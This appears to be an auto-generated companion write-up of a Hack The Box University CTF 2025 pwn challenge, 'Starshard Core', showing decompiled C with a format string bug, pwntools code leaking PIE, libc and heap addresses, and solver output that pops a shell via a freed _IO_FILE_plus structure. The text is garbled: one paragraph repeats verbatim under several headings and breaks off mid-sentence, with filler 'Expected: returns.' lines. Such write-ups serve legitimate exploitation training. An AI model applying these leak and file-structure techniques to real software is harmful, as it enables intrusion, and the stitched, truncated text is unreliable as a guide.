# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C71FF0C64F40F35`
> Repository: hackthebox/university-ctf-2025
> Original path: pwn/Starshard Core/README.md
> Source: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/pwn/Starshard%20Core/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** University CTF 2025
**Difficulty:** 

## Description

Starshard Core ​ 19th December 2025 ​ Prepared By: 131LL ​ Challenge Author(s): 131LL ​ Difficulty: Medium

## Concept

Starshard Core ​ 19th December 2025 ​ Prepared By: 131LL ​ Challenge Author(s): 131LL ​ Difficulty: Medium

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Leaking addresses with format string attacks
- Familiarity with basic heap concepts

## Tools

python, gdb, checksec, file, ghidra

## Phases

### analysis: Protections

Let's start by running file and checksec against the binary we are given: We do not really find anything interesting here.

```bash
file starshard_core
starshard_core: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter glibc/ld-2.34.so, for GNU/Linux 3.2.0, BuildID[sha1]=bdf30acf784bc14c236f0f384162aa3348c6c049, with debug_info, not stripped

checksec --file=starshard_core
  Arch:     amd64-64-little
  RELRO:    Full RELRO
  Stack:    Canary found
  NX:       NX enabled
  PIE:      PIE enabled
  RUNPATH:  b'./glibc'
```

### analysis: Program Interface

Let's run the binary and see what we get: First, we are prompted to enter our name, and then we are greeted with a menu of 5 options.

```bash
./starshard_core
          ____
       .-" +' "-.
      /.'.'A_'*`.\
     |:.*'/\\-\.':|
     |:.'.||"|.'*:|
      \:~^~^~^~^:/
       /`-....-'\
      /          \
      `-.,____,.-'

Tinselwick Tinkerer Name: 131LL
=== Welcome 131LL — Starshard Console ===

[1] Arm Starshard Routine
[2] Attach Wish-Script Fragment
[3] Cancel Routine
[4] Commit Routine
[5] Quit
>
```

### analysis: Disassembly ⛏️

Taking a closer look with Ghidra, and look for potential bugs in the code. main: Straight from the start, we can see a format string vulnerability here, since printf is not being used with a format specifier. This means we can leak addresses, and calculate the PIE base as well as libc. We cannot however obtain a heap leak through this, because at this point the heap is not even initialized yet. arm_routine: This is the function called when we select the first option on the menu. It first opens a

```c
setup();
banner();
printf("Tinselwick Tinkerer Name: ");
pcVar2 = fgets(console_state.tinkerer_name,0x10,stdin);
if (pcVar2 == (char *)0x0) {
  puts("[!] Input error.");
  return 1;
}
sVar3 = strcspn(console_state.tinkerer_name,"\n");
console_state.tinkerer_name[sVar3] = '\0';
printf("=== Welcome ");
printf(console_state.tinkerer_name);
puts(&DAT_00102317);
```

**Expected:** returns.

### analysis: Disassembly ⛏️ (command 2)

Taking a closer look with Ghidra, and look for potential bugs in the code. main: Straight from the start, we can see a format string vulnerability here, since printf is not being used with a format specifier. This means we can leak addresses, and calculate the PIE base as well as libc. We cannot however obtain a heap leak through this, because at this point the heap is not even initialized yet. arm_routine: This is the function called when we select the first option on the menu. It first opens a

```c
void arm_routine(void)
{
  int iVar1;
  int ch;
  size_t i;
  
  console_state.core_log = (FILE *)fopen("starshard_core.txt","a");
  if ((FILE *)console_state.core_log == (FILE *)0x0) {
    perror("fopen");
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  setvbuf((FILE *)console_state.core_log,(char *)0x0,2,0);
  printf("Enter Starshard Routine Name: ");
  i = 0;
  while (i < 0x18) {
    iVar1 = fgetc(stdin);
    if ((iVar1 == -1) || (iVar1 == 10)) break;
    console_state.spell_name[i] = (char)iVar1;
    i = i + 1;
  }
  printf(&DAT_001020ef,0x104070);
  return;
}
```

**Expected:** returns.

### analysis: Disassembly ⛏️ (command 3)

Taking a closer look with Ghidra, and look for potential bugs in the code. main: Straight from the start, we can see a format string vulnerability here, since printf is not being used with a format specifier. This means we can leak addresses, and calculate the PIE base as well as libc. We cannot however obtain a heap leak through this, because at this point the heap is not even initialized yet. arm_routine: This is the function called when we select the first option on the menu. It first opens a

```c
void feed_fragment(void)
{
  long lVar1;
  char *pcVar2;
  long in_FS_OFFSET;
  char size_str [16];
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (console_state.core_log == (FILE *)0x0) {
    puts("[!] No active Starshard routine.");
  }
  else {
    console_state.spell_fragment = (char *)0x0;
    console_state.fragment_sz = 0;
    printf("Wish-Script Fragment Size: ");
    size_str[0] = '\0';
    size_str[1] = '\0';
    size_str[2] = '\0';
    size_str[3] = '\0';
    size_str[4] = '\0';
    size_str[5] = '\0';
    size_str[6] = '\0';
    size_str[7] = '\0';
    size_str[8] = '\0';
    size_str[9] = '\0';
    size_str[10] = '\0';
    size_str[0xb] = '\0';
    size_str[0xc] = '\0';
    size_str[0xd] = '\0';
    size_str[0xe] = '\0';
    size_str[0xf] = '\0';
    pcVar2 = fgets(size_str,0x10,stdin);
    if (pcVar2 == (char *)0x0) {
      puts("[!] Invalid input.");
    }
    else {
      console_state.fragment_sz = strtoull(size_str,(char **)0x0,10);
      if (console_state.fragment_sz < 0x1f5) {
        console_state.spell_fragment = (char *)malloc(console_state.fragment_sz);
        if (console_state.spell_fragment == (char *)0x0) {
          perror("malloc");
                    /* WARNING: Subroutine does not return */
          exit(1);
        }
        puts("Input Wish-Script Fragment:");
        pcVar2 = fgets(console_state.spell_fragment,(int)console_state.fragment_sz + -1,stdin);
        if (pcVar2 == (char *)0x0) {
          puts("[!] Fragment input error.");
        }
        else {
          puts("[*] Fragment Stored.");
        }
      }
      else {
        puts("[!] Fragment exceeds safe sparkle limit.");
      }
    }
  }
  if (lVar1 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}
```

**Expected:** returns.

### exploitation: Exploitation

We have a few findings by reading the code that helps us get started. When fopen is called, an _IO_FILE_plus structure is allocated on the heap. Naturally, when fclose is called, that structure is freed. Let's take a look at how this structure looks after we have opened the starshard_core.txt file: Leveraging the bug found in cancel_routine, we can: 1. Use arm_routine to get the program to allocate the _IO_FILE_plus structure 2. Use cancel_routine to free that structure but keep the pointer 3. U

Documented artifact:
$1 = {
  file = {
    _flags = -72534905,
    _IO_read_ptr = 0x55555555c323 "",
    _IO_read_end = 0x55555555c323 "",
    _IO_read_base = 0x55555555c323 "",
    _IO_write_base = 0x55555555c323 "",
    _IO_write_ptr = 0x55555555c323 "",
    _IO_write_end = 0x55555555c323 "",
    _IO_buf_base = 0x55555555c323 "",
    _IO_buf_end = 0x55555555c324 "",
    _IO_save_base = 0x0,
    _IO_backup_base = 0x0,
    _IO_save_end = 0x0,
    _markers = 0x0,
    _chain = 0x7ffff7e19680 ,
    _fileno = 3,
    _flags2 = 0,
    _old_offset = 0,
    _cur_column = 0,
    _vtable_offset = 0 '\000',
    _shortbuf = "",
    _lock = 0x55555555c380,
    _offset = -1,
    _codecvt = 0x0,
    _wide_data = 0x55555555c390,
    _freeres_list = 0x0,
    _freeres_buf = 0x0,
    __pad5 = 0,
    _mode = 0,
    _unused2 = '\000' 
  },
  vtable = 0x7ffff7e1a560 
}

### exploitation: Exploitation (command 2)

We have a few findings by reading the code that helps us get started. When fopen is called, an _IO_FILE_plus structure is allocated on the heap. Naturally, when fclose is called, that structure is freed. Let's take a look at how this structure looks after we have opened the starshard_core.txt file: Leveraging the bug found in cancel_routine, we can: 1. Use arm_routine to get the program to allocate the _IO_FILE_plus structure 2. Use cancel_routine to free that structure but keep the pointer 3. U

```python
# helper functions:
def arm(name=b"0xdeadbeef"):
  r.sendline(b"1")
  r.sendlineafter(b"Name: ", name)
  return r.recv(1024)

def attach(size, fragment):
  r.sendline(b"2")
  r.sendlineafter(b"Size: ", str(size).encode())
  r.sendlineafter(b"Fragment:\n", fragment)

r.sendlineafter(b"Name: ", b"%10$p.%29$p")
r.recvuntil(b"Welcome ")
leaks = [int(s, 0x10) for s in  r.recvuntil(b" ").decode().split(".")]
print([hex(x) for x in leaks])
elf.address = leaks[0] - 0x40
libc.address = leaks[1] - 0x2e07d
print(f"libc @ {hex(libc.address)}")
print(f"elf  @ {hex(elf.address)}")
assert libc.address & 0xfff == 0, "libc leak failed"
assert elf.address & 0xfff == 0, "PIE leak failed"
```

### exploitation: Exploitation (command 3)

We have a few findings by reading the code that helps us get started. When fopen is called, an _IO_FILE_plus structure is allocated on the heap. Naturally, when fclose is called, that structure is freed. Let's take a look at how this structure looks after we have opened the starshard_core.txt file: Leveraging the bug found in cancel_routine, we can: 1. Use arm_routine to get the program to allocate the _IO_FILE_plus structure 2. Use cancel_routine to free that structure but keep the pointer 3. U

```python
heap_base = u64(arm(name=b"A" * 24).split(b"A"*24)[1][:6].ljust(8, b"\x00")) - 0x2a0
print(f"heap @ {hex(heap_base)}")
assert heap_base & 0xfff == 0, "heap leak failed"
```

### exploitation: Solution

Having successfully exploited the _IO_FILE_plus structure, we can pop a shell.

```bash
./solver.py

libc @ 0x7362952e5000
elf  @ 0x5667b0622000
heap @ 0x5667cfc40000
Triggering fwrite...
[*] Switching to interactive mode
[*] Fragment Stored.

[1] Arm Starshard Routine
[2] Attach Wish-Script Fragment
[3] Cancel Routine
[4] Commit Routine
[5] Quit
$ ls
flag.txt
glibc
starshard_core
starshard_core.txt
cat flag.txt
<REDACTED_FLAG>
```

## Source

- Repository: `hackthebox/university-ctf-2025`
- Path: `pwn/Starshard Core/README.md`
- Commit: `9b92e41b064dcb366cb530282f6cd6bcb5e95522`
- URL: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/pwn/Starshard%20Core/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
